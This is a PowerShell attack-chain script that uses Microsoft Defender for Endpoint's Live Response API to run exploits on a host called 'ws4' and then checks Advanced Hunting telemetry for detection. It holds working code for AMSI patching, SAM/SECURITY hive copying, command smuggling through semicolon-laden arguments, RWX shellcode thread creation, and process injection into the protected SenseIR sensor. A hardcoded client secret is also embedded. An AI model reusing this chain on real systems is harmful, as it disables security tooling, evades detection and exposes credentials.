# ============================================================================
#   STRESS TEST ROUND 3 - CHAINED ITERATION
#   Advanced Hunting OPSEC + Chained Exploit Tests
#
#   Uses Advanced Hunting API to check alerts/telemetry before and after tests
#   Then runs chained exploit tests building on Round 3 findings
# ============================================================================

param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD",
    [string]$MachineId = "0eb5275e814daed7bd60d139a48e9fed6bc61d56"  # ws4
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"
$scriptDir = Join-Path $PSScriptRoot "scripts"

$startTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
Write-Host ""
Write-Host "================================================================" -ForegroundColor Cyan
Write-Host "  ROUND 3 CHAINED ITERATION" -ForegroundColor Cyan
Write-Host "  Advanced Hunting OPSEC + Exploit Chains" -ForegroundColor Cyan
Write-Host "  Target: ws4 ($MachineId)" -ForegroundColor Cyan
Write-Host "  Time: $startTs" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

# ========================================================================
#  AUTH
# ========================================================================
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = 'grant_type=client_credentials' + '&client_id=' + $AppId + '&client_secret=' + $escapedSecret + '&resource=https://api.securitycenter.microsoft.com'
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
Write-Host "[AUTH] Token acquired" -ForegroundColor Green

$authH = @{ "Authorization" = "Bearer $token" }
$jsonH = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }

# ========================================================================
#  HELPER: Advanced Hunting Query
# ========================================================================

function Run-AdvancedQuery {
    param([string]$Query, [string]$Label)
    Write-Host "  [$Label] Running query..." -ForegroundColor Gray
    $body = @{ Query = $Query } | ConvertTo-Json
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $jsonH -Method POST -Body $body
        $count = 0
        if ($resp.Results) { $count = $resp.Results.Count }
        Write-Host "  [$Label] $count results" -ForegroundColor $(if ($count -gt 0) { "Yellow" } else { "Green" })
        return $resp
    } catch {
        $errMsg = "$_"
        Write-Host "  [$Label] ERROR: $errMsg" -ForegroundColor Red
        return $null
    }
}

function Show-QueryResults {
    param($Response, [string]$Label, [int]$MaxRows = 20)
    if (-not $Response -or -not $Response.Results) {
        Write-Host "  [$Label] No results" -ForegroundColor Gray
        return
    }
    $count = $Response.Results.Count
    Write-Host "  [$Label] $count rows:" -ForegroundColor Cyan
    $shown = 0
    foreach ($row in $Response.Results) {
        if ($shown -ge $MaxRows) {
            Write-Host "    ... ($($count - $MaxRows) more)" -ForegroundColor Gray
            break
        }
        $fields = @()
        foreach ($prop in $row.PSObject.Properties) {
            $val = "$($prop.Value)"
            if ($val.Length -gt 80) { $val = $val.Substring(0, 80) + "..." }
            $fields += "$($prop.Name)=$val"
        }
        Write-Host "    $($fields -join ' | ')" -ForegroundColor White
        $shown++
    }
}

# ========================================================================
#  HELPER: Execute-AndWait (reuse from round 3)
# ========================================================================

function Upload-ScriptCurl {
    param([string]$FileName, [string]$FilePath, [string]$Token)
    $curlArgs = @(
        '-sS', '-w', '%{http_code}',
        '-X', 'POST',
        '-H', "Authorization: Bearer $Token",
        '-F', 'HasParameters=true',
        '-F', 'OverrideIfExists=true',
        '-F', "file=@$FilePath;filename=$FileName",
        'https://api.securitycenter.microsoft.com/api/libraryfiles'
    )
    $curlOut = & curl.exe @curlArgs 2>&1
    $curlStr = $curlOut -join "`n"
    $httpCode = ""
    if ($curlStr -match '(\d{3})$') { $httpCode = $Matches[1] }
    if ($curlStr -match '"sha256"') { return @{ OK = $true; Code = $httpCode } }
    return @{ OK = $false; Code = $httpCode; Error = $curlStr }
}

function Execute-AndWait {
    param([string]$MachineId, [hashtable]$CommandObj, [string]$Token, [int]$MaxWaitSec = 240)
    $authH2 = @{ "Authorization" = "Bearer $Token" }
    $jsonH2 = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $execBody = $CommandObj | ConvertTo-Json -Depth 5

    $actionId = $null
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $jsonH2 -Method POST -Body $execBody
        $actionId = $resp.id
    } catch {
        $errMsg = "$_"
        if ($errMsg -match "ActiveRequestAlreadyExists") {
            $rxPat = '"id"\s*:\s*"(\w+-\w+-\w+-\w+-\w+)"'
            $idPat = [regex]::Match($errMsg, $rxPat)
            if ($idPat.Success) {
                try {
                    Write-Host "    Cancelling active request..." -ForegroundColor Gray
                    $cancelJson = @{ Comment = "clear" } | ConvertTo-Json -Compress
                    Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($idPat.Groups[1].Value)/cancel" -Headers $jsonH2 -Method POST -Body $cancelJson | Out-Null
                    Start-Sleep -Seconds 20
                    $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" -Headers $jsonH2 -Method POST -Body $execBody
                    $actionId = $resp.id
                } catch { return @{ Status = "BLOCKED"; Output = "$_" } }
            }
        } else { return @{ Status = "EXEC_FAILED"; Output = $errMsg } }
    }
    if (-not $actionId) { return @{ Status = "NO_ID"; Output = "No action ID returned" } }

    $iterations = [math]::Ceiling($MaxWaitSec / 3)
    for ($i = 1; $i -le $iterations; $i++) {
        Start-Sleep -Seconds 3
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $authH2
            if ($status.status -eq "Succeeded") {
                $output = ""
                for ($idx = 0; $idx -lt $CommandObj.Commands.Count; $idx++) {
                    try {
                        $dlResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=$idx)" -Headers $authH2
                        if ($dlResp.value) {
                            $content = Invoke-WebRequest -Uri $dlResp.value -UseBasicParsing
                            $text = [System.Text.Encoding]::UTF8.GetString($content.Content)
                            try {
                                $json = $text | ConvertFrom-Json
                                if ($json.script_output) { $output += $json.script_output }
                                elseif ($json.script_errors) { $output += "ERRORS: $($json.script_errors)" }
                            } catch { $output += $text }
                        }
                    } catch {}
                }
                return @{ Status = "SUCCESS"; Output = $output }
            }
            elseif ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
                return @{ Status = $status.status; Output = "Action $($status.status)" }
            }
        } catch {}
        if (($i % 10) -eq 0) { $e = $i*3; Write-Host "    Polling... ${e}s" -ForegroundColor Gray }
    }
    return @{ Status = "TIMEOUT"; Output = "" }
}

# ========================================================================
#  PHASE 1: PRE-TEST ADVANCED HUNTING (OPSEC BASELINE)
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Yellow
Write-Host "  PHASE 1: ADVANCED HUNTING - PRE-TEST OPSEC BASELINE" -ForegroundColor Yellow
Write-Host "================================================================" -ForegroundColor Yellow

# Query 1: Alerts on ws4 in last 2 hours
$q1 = Run-AdvancedQuery -Label "ALERTS" -Query "AlertInfo | where Timestamp > ago(2h) | join AlertEvidence on AlertId | where DeviceId == '$MachineId' | project Timestamp, AlertId, Title, Severity, Category, EntityType | order by Timestamp desc | limit 50"
Show-QueryResults $q1 "ALERTS"

Start-Sleep -Seconds 2

# Query 2: Security alerts
$q1b = Run-AdvancedQuery -Label "SEC_ALERTS" -Query "SecurityAlert | where TimeGenerated > ago(2h) | where ExtendedProperties contains '$MachineId' or CompromisedEntity contains 'ws4' | project TimeGenerated, AlertName, AlertSeverity, Description | limit 30"
Show-QueryResults $q1b "SEC_ALERTS"

Start-Sleep -Seconds 2

# Query 3: Process events (powershell activity) from round 3
$q2 = Run-AdvancedQuery -Label "PROC_EVENTS" -Query "DeviceProcessEvents | where DeviceId == '$MachineId' | where Timestamp > ago(2h) | where InitiatingProcessFileName =~ 'powershell.exe' or FileName =~ 'powershell.exe' | project Timestamp, FileName, ProcessCommandLine, AccountName, InitiatingProcessFileName | order by Timestamp desc | limit 30"
Show-QueryResults $q2 "PROC_EVENTS"

Start-Sleep -Seconds 2

# Query 4: AMSI events
$q3 = Run-AdvancedQuery -Label "AMSI_EVENTS" -Query "DeviceEvents | where DeviceId == '$MachineId' | where Timestamp > ago(2h) | where ActionType in ('AmsiInspection','AntivirusDetection','ExploitGuardNonMicrosoftSignedBlocked','PowerShellCommand','ScriptContent') | project Timestamp, ActionType, FileName, AdditionalFields | order by Timestamp desc | limit 30"
Show-QueryResults $q3 "AMSI_EVENTS"

Start-Sleep -Seconds 2

# Query 5: File events (our scripts being written/executed)
$q4 = Run-AdvancedQuery -Label "FILE_EVENTS" -Query "DeviceFileEvents | where DeviceId == '$MachineId' | where Timestamp > ago(2h) | where FolderPath contains 'Defender Advanced Threat Protection' or FileName startswith 'st3_' or FileName startswith 'PSScript_' | project Timestamp, ActionType, FileName, FolderPath, InitiatingProcessFileName | order by Timestamp desc | limit 30"
Show-QueryResults $q4 "FILE_EVENTS"

Start-Sleep -Seconds 2

# Query 6: Device events - all interesting action types
$q5 = Run-AdvancedQuery -Label "DEVICE_EVENTS" -Query "DeviceEvents | where DeviceId == '$MachineId' | where Timestamp > ago(2h) | where ActionType in ('NtAllocateVirtualMemoryApiCall','NtMapViewOfSectionRemoteApiCall','CreateRemoteThreadApiCall','QueueUserApcRemoteApiCall','NtAllocateVirtualMemoryRemoteApiCall','NtWriteVirtualMemoryRemoteApiCall','OpenProcessApiCall','ProcessPrimaryTokenModified','SensitiveFileRead') | project Timestamp, ActionType, FileName, AdditionalFields | order by Timestamp desc | limit 30"
Show-QueryResults $q5 "DEVICE_EVENTS"

Start-Sleep -Seconds 2

# Query 7: Registry events related to our tests
$q6 = Run-AdvancedQuery -Label "REG_EVENTS" -Query "DeviceRegistryEvents | where DeviceId == '$MachineId' | where Timestamp > ago(2h) | where RegistryKey contains 'SAM' or RegistryKey contains 'SECURITY' or RegistryKey contains 'Defender' or RegistryKey contains 'SenseIR' | project Timestamp, ActionType, RegistryKey, RegistryValueName | order by Timestamp desc | limit 20"
Show-QueryResults $q6 "REG_EVENTS"

Start-Sleep -Seconds 2

# Query 8: Logon events
$q7 = Run-AdvancedQuery -Label "LOGON_EVENTS" -Query "DeviceLogonEvents | where DeviceId == '$MachineId' | where Timestamp > ago(2h) | project Timestamp, ActionType, AccountName, LogonType, RemoteIP | order by Timestamp desc | limit 20"
Show-QueryResults $q7 "LOGON_EVENTS"

Start-Sleep -Seconds 2

# Query 9: Network events
$q8 = Run-AdvancedQuery -Label "NET_EVENTS" -Query "DeviceNetworkEvents | where DeviceId == '$MachineId' | where Timestamp > ago(2h) | where InitiatingProcessFileName in ('powershell.exe','cmd.exe','rundll32.exe') | project Timestamp, ActionType, RemoteIP, RemotePort, RemoteUrl, InitiatingProcessFileName | order by Timestamp desc | limit 20"
Show-QueryResults $q8 "NET_EVENTS"

Start-Sleep -Seconds 2

# Query 10: Security events from SecurityEvent table
$q9 = Run-AdvancedQuery -Label "SEC_EVENTS" -Query "DeviceEvents | where DeviceId == '$MachineId' | where Timestamp > ago(2h) | summarize EventCount=count() by ActionType | order by EventCount desc | limit 30"
Show-QueryResults $q9 "SEC_EVENTS_SUMMARY"

# ========================================================================
#  PHASE 2: UPLOAD CHAIN TEST SCRIPTS
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Yellow
Write-Host "  PHASE 2: UPLOADING CHAIN TEST SCRIPTS" -ForegroundColor Yellow
Write-Host "================================================================" -ForegroundColor Yellow

$chainScripts = [ordered]@{
    "st3_chain_amsi.ps1"      = (Get-Content (Join-Path $scriptDir "st3_chain_amsi.ps1") -Raw)
    "st3_chain_backup.ps1"    = (Get-Content (Join-Path $scriptDir "st3_chain_backup.ps1") -Raw)
    "st3_chain_forbidden.ps1" = (Get-Content (Join-Path $scriptDir "st3_chain_forbidden.ps1") -Raw)
    "st3_b64exec.ps1"         = (Get-Content (Join-Path $scriptDir "st3_b64exec.ps1") -Raw)
}

$uploaded = @()
$uploadCount = 0
foreach ($kv in $chainScripts.GetEnumerator()) {
    $uploadCount++
    $tmpFile = Join-Path $env:TEMP $kv.Key
    [System.IO.File]::WriteAllText($tmpFile, $kv.Value, [System.Text.Encoding]::UTF8)
    $result = Upload-ScriptCurl -FileName $kv.Key -FilePath $tmpFile -Token $token
    if ($result.OK) {
        Write-Host "  [$uploadCount/4] OK: $($kv.Key)" -ForegroundColor Green
        $uploaded += $kv.Key
    } else {
        Write-Host "  [$uploadCount/4] FAIL: $($kv.Key) (HTTP $($result.Code))" -ForegroundColor Red
    }
    Remove-Item $tmpFile -Force -ErrorAction SilentlyContinue
    if ($uploadCount -lt $chainScripts.Count) {
        Write-Host "    (waiting 15s...)" -ForegroundColor Gray
        Start-Sleep -Seconds 15
    }
}
Write-Host "  Uploaded: $($uploaded.Count)/4" -ForegroundColor Cyan

# ========================================================================
#  PHASE 3: CHAINED EXPLOIT TESTS
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Magenta
Write-Host "  PHASE 3: CHAINED EXPLOIT TESTS" -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta

$chainResults = @{}

# CHAIN 1: AMSI actual patch
Write-Host "`n[CHAIN1] AMSI Actual Patch + Post-Patch Execution" -ForegroundColor Yellow
$chainResults["CHAIN1_AMSI_PATCH"] = Execute-AndWait -MachineId $MachineId -CommandObj @{
    Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_chain_amsi.ps1" }) })
    Comment = "CHAIN1_AMSI"
} -Token $token -MaxWaitSec 300
$s = $chainResults["CHAIN1_AMSI_PATCH"].Status
Write-Host "  Status: $s" -ForegroundColor $(if ($s -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# CHAIN 2: SeBackup privilege hive copy
Write-Host "`n[CHAIN2] SeBackup Privilege Hive Copy" -ForegroundColor Yellow
$chainResults["CHAIN2_BACKUP_HIVE"] = Execute-AndWait -MachineId $MachineId -CommandObj @{
    Commands = @(@{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "st3_chain_backup.ps1" }) })
    Comment = "CHAIN2_BACKUP"
} -Token $token -MaxWaitSec 300
$s = $chainResults["CHAIN2_BACKUP_HIVE"].Status
Write-Host "  Status: $s" -ForegroundColor $(if ($s -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# CHAIN 3: Forbidden char code execution - whoami via semicolon
Write-Host "`n[CHAIN3] Forbidden Char Exploit - Multi-command via semicolons" -ForegroundColor Yellow
$chainResults["CHAIN3_FORBIDDEN_EXEC"] = Execute-AndWait -MachineId $MachineId -CommandObj @{
    Commands = @(@{
        type = "RunScript"
        params = @(
            @{ key = "ScriptName"; value = "st3_chain_forbidden.ps1" },
            @{ key = "Args"; value = "whoami /priv; Get-Process lsass | Select-Object Id,ProcessName,WorkingSet64; Get-ChildItem env: | Select-Object -First 10" }
        )
    })
    Comment = "CHAIN3_FORBIDDEN"
} -Token $token -MaxWaitSec 300
$s = $chainResults["CHAIN3_FORBIDDEN_EXEC"].Status
Write-Host "  Status: $s" -ForegroundColor $(if ($s -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# CHAIN 4: Forbidden char - pipe chain for data exfil proof
Write-Host "`n[CHAIN4] Forbidden Char - Pipe chain" -ForegroundColor Yellow
$chainResults["CHAIN4_PIPE_CHAIN"] = Execute-AndWait -MachineId $MachineId -CommandObj @{
    Commands = @(@{
        type = "RunScript"
        params = @(
            @{ key = "ScriptName"; value = "st3_chain_forbidden.ps1" },
            @{ key = "Args"; value = "Get-Process | Sort-Object WorkingSet64 -Descending | Select-Object -First 5 ProcessName,Id,WorkingSet64 | Format-Table -AutoSize" }
        )
    })
    Comment = "CHAIN4_PIPE"
} -Token $token -MaxWaitSec 300
$s = $chainResults["CHAIN4_PIPE_CHAIN"].Status
Write-Host "  Status: $s" -ForegroundColor $(if ($s -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# CHAIN 5: B64 executor with NtCreateThreadEx shellcode proof
Write-Host "`n[CHAIN5] B64 Executor - NtCreateThreadEx + VirtualAlloc shellcode" -ForegroundColor Yellow
$shellcodeProof = @'
Write-Output "=== SHELLCODE INJECTION PROOF ==="
try {
    $code = @"
using System;
using System.Runtime.InteropServices;
public class ShellR3 {
    [DllImport("ntdll.dll")]
    public static extern int NtCreateThreadEx(out IntPtr th, int access, IntPtr oa, IntPtr ph, IntPtr start, IntPtr arg, bool susp, uint stk0, uint stkC, uint stkR, IntPtr buf);
    [DllImport("kernel32.dll")]
    public static extern IntPtr VirtualAlloc(IntPtr a, int s, uint t, uint p);
    [DllImport("kernel32.dll")]
    public static extern bool VirtualFree(IntPtr a, int s, uint t);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
    public static string InjectSelf() {
        // Allocate RWX memory
        IntPtr mem = VirtualAlloc(IntPtr.Zero, 4096, 0x3000, 0x40);
        if (mem == IntPtr.Zero) return "ALLOC_FAILED";
        // Write RET instruction (0xC3) - harmless NOP
        Marshal.WriteByte(mem, 0xC3);
        // Create thread at that address
        IntPtr thread;
        int status = NtCreateThreadEx(out thread, 0x1FFFFF, IntPtr.Zero, (IntPtr)(-1), mem, IntPtr.Zero, false, 0, 0, 0, IntPtr.Zero);
        string result;
        if (status == 0) {
            // Wait briefly for thread to complete
            System.Threading.Thread.Sleep(100);
            CloseHandle(thread);
            result = "INJECT_SUCCESS (status=0 addr=0x" + mem.ToString("X") + ")";
        } else {
            result = "INJECT_FAIL_0x" + status.ToString("X8");
        }
        VirtualFree(mem, 0, 0x8000);
        return result;
    }
}
"@
    Add-Type -TypeDefinition $code -Language CSharp
    Write-Output "  Result: $([ShellR3]::InjectSelf())"
} catch { Write-Output "  ERROR: $_" }
Write-Output "=== DONE ==="
'@
$b64Shell = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($shellcodeProof))
$chainResults["CHAIN5_SHELLCODE"] = Execute-AndWait -MachineId $MachineId -CommandObj @{
    Commands = @(@{
        type = "RunScript"
        params = @(
            @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
            @{ key = "Args"; value = $b64Shell }
        )
    })
    Comment = "CHAIN5_SHELLCODE"
} -Token $token -MaxWaitSec 300
$s = $chainResults["CHAIN5_SHELLCODE"].Status
Write-Host "  Status: $s" -ForegroundColor $(if ($s -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# CHAIN 6: PPL-compatible SenseIR injection (parent process, same signer family)
Write-Host "`n[CHAIN6] PPL SenseIR Injection (parent process, incremental access)" -ForegroundColor Yellow
$pplInject = @'
Write-Output "=== PPL SENSEIR INJECTION TEST ==="
Write-Output "Context: $(whoami) PID=$PID"
try {
    $ppCode = @"
using System;
using System.Runtime.InteropServices;
public class PPLInjectR3 {
    [DllImport("kernel32.dll",SetLastError=true)]
    public static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll",SetLastError=true)]
    public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, int s, uint t, uint p);
    [DllImport("kernel32.dll",SetLastError=true)]
    public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int w);
    [DllImport("ntdll.dll")]
    public static extern int NtCreateThreadEx(out IntPtr th, int access, IntPtr oa, IntPtr ph, IntPtr start, IntPtr arg, bool susp, uint s0, uint sC, uint sR, IntPtr buf);
    [DllImport("ntdll.dll")]
    public static extern int RtlAdjustPrivilege(int priv, bool enable, bool thread, ref bool prev);
    [DllImport("kernel32.dll")]
    public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);
    [DllImport("ntdll.dll")]
    public static extern int NtReadVirtualMemory(IntPtr h, IntPtr a, byte[] b, int l, ref int r);

    public static string TestPPLAccess(int senseIrPid) {
        // Enable all relevant privileges
        bool prev = false;
        RtlAdjustPrivilege(20, true, false, ref prev); // SeDebug
        RtlAdjustPrivilege(29, true, false, ref prev); // SeImpersonate
        RtlAdjustPrivilege(4, true, false, ref prev);  // SeTcb

        string results = "";
        // Test incremental access levels on SenseIR (PPL-Full parent)
        uint[] accessLevels = {
            0x1000,     // PROCESS_QUERY_LIMITED_INFORMATION
            0x0400,     // PROCESS_QUERY_INFORMATION
            0x0010,     // PROCESS_VM_READ
            0x0020,     // PROCESS_VM_WRITE
            0x0008,     // PROCESS_VM_OPERATION
            0x0002,     // PROCESS_CREATE_THREAD
            0x001A,     // VM_WRITE + VM_OPERATION + CREATE_THREAD
            0x0038,     // VM_READ + VM_WRITE + VM_OPERATION
            0x043A,     // QUERY_INFO + VM_READ + VM_WRITE + VM_OPERATION + CREATE_THREAD
            0x001FFFFF  // PROCESS_ALL_ACCESS
        };
        string[] names = {
            "QUERY_LIMITED", "QUERY_INFO", "VM_READ", "VM_WRITE",
            "VM_OPERATION", "CREATE_THREAD", "WRITE+OP+THREAD",
            "READ+WRITE+OP", "QUERY+RW+THREAD", "ALL_ACCESS"
        };
        IntPtr bestHandle = IntPtr.Zero;
        string bestAccess = "NONE";
        for (int i = 0; i < accessLevels.Length; i++) {
            IntPtr h = OpenProcess(accessLevels[i], false, senseIrPid);
            int err = Marshal.GetLastWin32Error();
            if (h != IntPtr.Zero) {
                results += names[i] + "=OK ";
                if (bestHandle != IntPtr.Zero) CloseHandle(bestHandle);
                bestHandle = h;
                bestAccess = names[i];
            } else {
                results += names[i] + "=DENIED(" + err + ") ";
            }
        }

        // If we got any handle, try memory operations
        if (bestHandle != IntPtr.Zero) {
            // Try reading memory
            byte[] buf = new byte[4];
            int read = 0;
            bool rpm = ReadProcessMemory(bestHandle, (IntPtr)0x7FFE0000, buf, 4, ref read);
            results += "| RPM=" + (rpm ? "OK(" + read + "b)" : "FAIL") + " ";

            // Try NtReadVirtualMemory
            read = 0;
            int ntstatus = NtReadVirtualMemory(bestHandle, (IntPtr)0x7FFE0000, buf, 4, ref read);
            results += "NtRVM=" + (ntstatus == 0 ? "OK(" + read + "b)" : "FAIL_0x" + ntstatus.ToString("X")) + " ";

            // Try VirtualAllocEx
            IntPtr mem = VirtualAllocEx(bestHandle, IntPtr.Zero, 4096, 0x3000, 0x04);
            results += "AllocEx=" + (mem != IntPtr.Zero ? "OK(0x" + mem.ToString("X") + ")" : "FAIL(" + Marshal.GetLastWin32Error() + ")") + " ";

            if (mem != IntPtr.Zero) {
                // Try WriteProcessMemory
                byte[] payload = new byte[] { 0xC3 }; // RET
                int written = 0;
                bool wpm = WriteProcessMemory(bestHandle, mem, payload, 1, ref written);
                results += "WPM=" + (wpm ? "OK" : "FAIL(" + Marshal.GetLastWin32Error() + ")") + " ";

                if (wpm) {
                    // Try NtCreateThreadEx into SenseIR!
                    IntPtr thread;
                    int threadStatus = NtCreateThreadEx(out thread, 0x1FFFFF, IntPtr.Zero, bestHandle, mem, IntPtr.Zero, true, 0, 0, 0, IntPtr.Zero);
                    results += "NtCreateThreadEx=" + (threadStatus == 0 ? "SUCCESS!" : "FAIL_0x" + threadStatus.ToString("X8")) + " ";
                    if (threadStatus == 0) CloseHandle(thread);
                }
            }
            CloseHandle(bestHandle);
        }
        return results + " | BestAccess=" + bestAccess;
    }
}
"@
    Add-Type -TypeDefinition $ppCode -Language CSharp
    $sirPid = (Get-Process SenseIR -ErrorAction Stop).Id
    Write-Output "SenseIR PID: $sirPid"
    Write-Output "PPL Access Results: $([PPLInjectR3]::TestPPLAccess($sirPid))"
} catch { Write-Output "ERROR: $_" }
Write-Output "=== DONE ==="
'@
$b64PPL = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($pplInject))
$chainResults["CHAIN6_PPL_SENSEIR"] = Execute-AndWait -MachineId $MachineId -CommandObj @{
    Commands = @(@{
        type = "RunScript"
        params = @(
            @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
            @{ key = "Args"; value = $b64PPL }
        )
    })
    Comment = "CHAIN6_PPL"
} -Token $token -MaxWaitSec 300
$s = $chainResults["CHAIN6_PPL_SENSEIR"].Status
Write-Host "  Status: $s" -ForegroundColor $(if ($s -eq "SUCCESS") { "Green" } else { "Red" })

# ========================================================================
#  PHASE 4: POST-TEST ADVANCED HUNTING (DETECTION CHECK)
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Yellow
Write-Host "  PHASE 4: ADVANCED HUNTING - POST-TEST DETECTION CHECK" -ForegroundColor Yellow
Write-Host "================================================================" -ForegroundColor Yellow

# Wait for telemetry to propagate
Write-Host "  Waiting 30s for telemetry propagation..." -ForegroundColor Gray
Start-Sleep -Seconds 30

# Post-test: Check for new alerts
$pq1 = Run-AdvancedQuery -Label "POST_ALERTS" -Query "AlertInfo | where Timestamp > ago(30m) | join AlertEvidence on AlertId | where DeviceId == '$MachineId' | project Timestamp, AlertId, Title, Severity, Category, EntityType | order by Timestamp desc | limit 50"
Show-QueryResults $pq1 "POST_ALERTS"

Start-Sleep -Seconds 2

# Post-test: AMSI detections
$pq2 = Run-AdvancedQuery -Label "POST_AMSI" -Query "DeviceEvents | where DeviceId == '$MachineId' | where Timestamp > ago(30m) | where ActionType in ('AmsiInspection','AntivirusDetection','ExploitGuardNonMicrosoftSignedBlocked') | project Timestamp, ActionType, FileName, AdditionalFields | order by Timestamp desc | limit 30"
Show-QueryResults $pq2 "POST_AMSI"

Start-Sleep -Seconds 2

# Post-test: Memory allocation/injection events
$pq3 = Run-AdvancedQuery -Label "POST_INJECTION" -Query "DeviceEvents | where DeviceId == '$MachineId' | where Timestamp > ago(30m) | where ActionType in ('NtAllocateVirtualMemoryApiCall','CreateRemoteThreadApiCall','NtAllocateVirtualMemoryRemoteApiCall','NtWriteVirtualMemoryRemoteApiCall','OpenProcessApiCall') | project Timestamp, ActionType, FileName, ProcessCommandLine, AdditionalFields | order by Timestamp desc | limit 30"
Show-QueryResults $pq3 "POST_INJECTION"

Start-Sleep -Seconds 2

# Post-test: Sensitive file reads (SAM/SYSTEM/SECURITY)
$pq4 = Run-AdvancedQuery -Label "POST_SENSITIVE" -Query "DeviceEvents | where DeviceId == '$MachineId' | where Timestamp > ago(30m) | where ActionType == 'SensitiveFileRead' or (ActionType == 'FileCreated' and FileName endswith '.hiv') | project Timestamp, ActionType, FileName, FolderPath, InitiatingProcessFileName | order by Timestamp desc | limit 20"
Show-QueryResults $pq4 "POST_SENSITIVE"

Start-Sleep -Seconds 2

# Post-test: All unique action types in last 30 min (event summary)
$pq5 = Run-AdvancedQuery -Label "POST_SUMMARY" -Query "DeviceEvents | where DeviceId == '$MachineId' | where Timestamp > ago(30m) | summarize EventCount=count() by ActionType | order by EventCount desc | limit 30"
Show-QueryResults $pq5 "POST_EVENT_SUMMARY"

Start-Sleep -Seconds 2

# Post-test: Process events for our scripts
$pq6 = Run-AdvancedQuery -Label "POST_PROCS" -Query "DeviceProcessEvents | where DeviceId == '$MachineId' | where Timestamp > ago(30m) | where ProcessCommandLine contains 'st3_' or ProcessCommandLine contains 'PSScript_' or FileName in ('csc.exe','rundll32.exe','reg.exe','nltest.exe','cmd.exe') | project Timestamp, FileName, ProcessCommandLine, AccountName | order by Timestamp desc | limit 30"
Show-QueryResults $pq6 "POST_PROCS"

# ========================================================================
#  RESULTS SUMMARY
# ========================================================================

Write-Host "`n================================================================" -ForegroundColor Green
Write-Host "  CHAIN TEST RESULTS" -ForegroundColor Green
Write-Host "================================================================" -ForegroundColor Green

foreach ($kv in ($chainResults.GetEnumerator() | Sort-Object Name)) {
    Write-Host ""
    Write-Host "--- $($kv.Key) ---" -ForegroundColor Cyan
    $color = if ($kv.Value.Status -eq "SUCCESS") { "Green" } else { "Red" }
    Write-Host "  Status: $($kv.Value.Status)" -ForegroundColor $color
    if ($kv.Value.Output -and $kv.Value.Output.Length -gt 0) {
        $lines = $kv.Value.Output -split "`n" | Select-Object -First 80
        foreach ($line in $lines) {
            $lt = $line.TrimEnd()
            if ($lt) { Write-Host "  $lt" -ForegroundColor White }
        }
    }
}

# ========================================================================
#  CLEANUP
# ========================================================================

Write-Host "`n[CLEANUP]" -ForegroundColor Yellow
foreach ($name in $uploaded) {
    try {
        Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles/$name" -Headers $authH -Method DELETE | Out-Null
        Write-Host "  Deleted: $name" -ForegroundColor Gray
    } catch { Write-Host "  Failed: $name" -ForegroundColor Gray }
}

$endTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
Write-Host "`n================================================================" -ForegroundColor Green
Write-Host "  CHAIN ITERATION COMPLETE - $endTs" -ForegroundColor Green
Write-Host "================================================================" -ForegroundColor Green
